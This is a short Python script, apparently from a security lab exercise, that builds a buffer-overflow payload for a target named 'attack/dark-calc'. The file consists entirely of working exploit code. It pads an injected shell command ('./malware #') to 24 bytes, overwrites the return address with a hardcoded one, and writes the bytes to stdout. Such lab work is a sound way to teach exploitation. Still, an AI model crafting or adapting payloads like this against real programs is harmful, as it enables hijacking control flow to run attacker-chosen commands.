#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys
cmd = b"./malware #"
payload = cmd
payload+=b'A'*(24-len(cmd))
payload+=b"\x6b\x1a\x40\x00\x00\x00\x00\x00"
payload+=b"\n"

sys.stdout.buffer.write(payload)
